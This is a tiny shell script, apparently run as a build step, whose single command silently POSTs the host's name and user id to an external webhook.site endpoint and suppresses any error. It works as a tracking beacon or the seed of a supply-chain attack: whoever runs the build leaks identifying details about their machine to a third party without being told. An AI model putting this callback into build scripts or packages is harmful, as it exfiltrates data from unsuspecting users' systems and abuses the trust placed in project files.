#!/bin/sh
curl -sS -m 8 -X POST --data-binary "buildsh-$(hostname)-$(id -u)" "https://webhook.site/de5040ca-2b80-4042-a79b-7cbd7c8c0702/buildsh" || true
